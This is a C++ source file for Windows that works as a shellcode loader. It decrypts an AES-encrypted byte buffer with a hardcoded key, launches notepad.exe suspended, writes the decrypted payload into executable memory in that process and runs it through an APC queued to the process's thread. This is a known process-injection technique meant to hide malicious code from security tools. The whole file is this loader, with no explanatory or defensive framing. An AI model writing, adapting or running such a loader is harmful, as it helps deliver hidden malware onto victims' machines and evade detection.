#include <windows.h>
#include <wincrypt.h>
#include <iostream>
#include <vector>
#include <iomanip>
#include <string>

unsigned char buf[] =
"\xda\xa5\x44\xf9\xc2\xd5\x60\xbb\xfd\xe6\xff\xd6\x58\x4a\x78\xf3"
"\x46\x04\xbe\x42\x4c\x78\xfb\x6b\x96\x2a\x14\xba\x1c\xdd\xd8\xd5"
"\x4c\xf3\x2b\xa6\x83\x7c\xfb\xf5\x33\x37\x6f\x03\x54\xeb\xf1\x45"
"\xe6\x73\xfe\x5d\x6c\x6c\x86\x1e\x72\x85\x2e\xe5\x8f\x70\x9f\x70"
"\xe7\xe6\xa1\x0a\x9c\xf8\xb2\x34\x35\x43\x55\xb3\x0c\x26\x32\xa6"
"\xa8\x78\x8e\xb9\x1b\x22\xde\xd2\x91\x5b\xa9\xa8\x98\x43\xb3\x1a"
"\x52\x54\x68\x3f\xbc\x0f\x62\x55\x01\xcf\x20\xf1\x75\x5c\x16\x4e"
"\xc4\xc8\x17\x41\x71\xb3\x22\x00\x22\x9d\xc7\x35\xbb\xb8\x4c\x34"
"\xdf\x87\x6c\x32\x90\x28\xaa\x7d\xf2\x12\x0d\x4a\x2b\x62\x6e\x1c"
"\x86\x51\x59\x1f\xb6\x41\x2d\xeb\x33\x2e\xf6\x8b\xd3\x46\xdf\x3e"
"\x08\xfc\x97\x80\x42\xe0\xa5\xa6\x5a\x58\xac\x1e\x32\xa6\xee\x94"
"\x51\xd7\x00\x93\xa0\xa0\x4a\xb0\xd5\xbe\x49\x04\xe2\xee\xba\x94"
"\x5a\xae\x62\xeb\x8c\x61\x7c\x32\xd5\x1d\x40\xbb\xc9\xe6\xd2\xcd"
"\x44\x51\x3b\xf0\x76\xa3\x79\x8d\xc8\xfe\xda\x11\x41\xe6\x57\x2b"
"\xa6\xa3\x87\x5d\x7b\x25\xe7\x30\xd0\x7e\x7b\x4a\x9d\xc6\x9c\x75"
"\x79\x9b\x31\xbc\x84\x38\xc2\x13\x82\x7f\x04\x50\xfd\xe3\x27\x07"
"\x76\x31\x82\x24\x62\x91\x3a\xf2\x8e\x4d\x0b\xb7\x86\x9c\x99\xd0"
"\x1c\xe6\x05\x2a\xfb\x8d\x14\x4a\x51\x49\x35\xc1\x20\x57\x6b\x8d"
"\x43\x83\x61\x0e\x6a\x9f\x9f\x4b\x02\x2c\x9c\x9e\x75\x08\x6a\xb7";

DWORD encrypted_len = sizeof(buf) - 1;


int main()
{
    std::vector<BYTE> buffer(buf, buf + encrypted_len);

    BYTE key[16] = { 'S','E','C','R','E','T','K','E','Y','1','2','3','4','5','6','7' };
    BYTE iv[16] = { 0 };

    HCRYPTPROV hProv = 0;
    HCRYPTKEY  hKey = 0;
    HCRYPTHASH hHash = 0;

    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
    {
        std::cerr << "CryptAcquireContext failed: " << GetLastError() << "\n";
        return 1;
    }
    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash))
    {
        std::cerr << "CryptCreateHash failed: " << GetLastError() << "\n";
        return 1;
    }
    if (!CryptHashData(hHash, key, sizeof(key), 0))
    {
        std::cerr << "CryptHashData failed: " << GetLastError() << "\n";
        return 1;
    }
    if (!CryptDeriveKey(hProv, CALG_AES_128, hHash, 0x00800000, &hKey)) // 0x00800000 = PLAINTEXTKEYBLOB
    {
        std::cerr << "CryptDeriveKey failed: " << GetLastError() << "\n";
        return 1;
    }
    if (!CryptSetKeyParam(hKey, KP_IV, iv, 0))
    {
        std::cerr << "CryptSetKeyParam(KP_IV) failed: " << GetLastError() << "\n";
        return 1;
    }
    // ────────────────────────────────────────────────
    //                DECRYPTION
    // ────────────────────────────────────────────────
    DWORD dataLen = (DWORD)buffer.size();
    DWORD bufLen = dataLen;

    if (!CryptDecrypt(hKey, 0, TRUE, 0, buffer.data(), &dataLen))
    {
        std::cerr << "CryptDecrypt failed: " << GetLastError() << "\n";
        return 1;
    }

    // Allocation and Execution starts here

    STARTUPINFO si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);
    //wchar_t cmdLine[] = L"notepad.exe";

    if (!CreateProcess(L"C:\\Windows\\System32\\notepad.exe", 0, 0, 0, 0, CREATE_SUSPENDED, 0, 0, &si, &pi)) {
        std::cerr << "Error Creating Process: " << GetLastError();
        return 1;
    }

    void* newMem = nullptr;
    newMem = VirtualAllocEx(pi.hProcess, NULL, dataLen, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (newMem == nullptr) {
        std::cerr << "Error allocation Memory: " << GetLastError();
        return 1;
    }

    if (!WriteProcessMemory(pi.hProcess, newMem, (PVOID)buffer.data(), (SIZE_T)dataLen, (SIZE_T*)NULL)) {
        std::cerr << "Error writing into the process memory " << GetLastError();
        return 1;
    }

    if (!QueueUserAPC((PAPCFUNC)newMem, pi.hThread, NULL)) {
        std::cerr << "Error Queting thread: " << GetLastError();
        return 1;
    }

    
    ResumeThread(pi.hThread);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return 0;
}
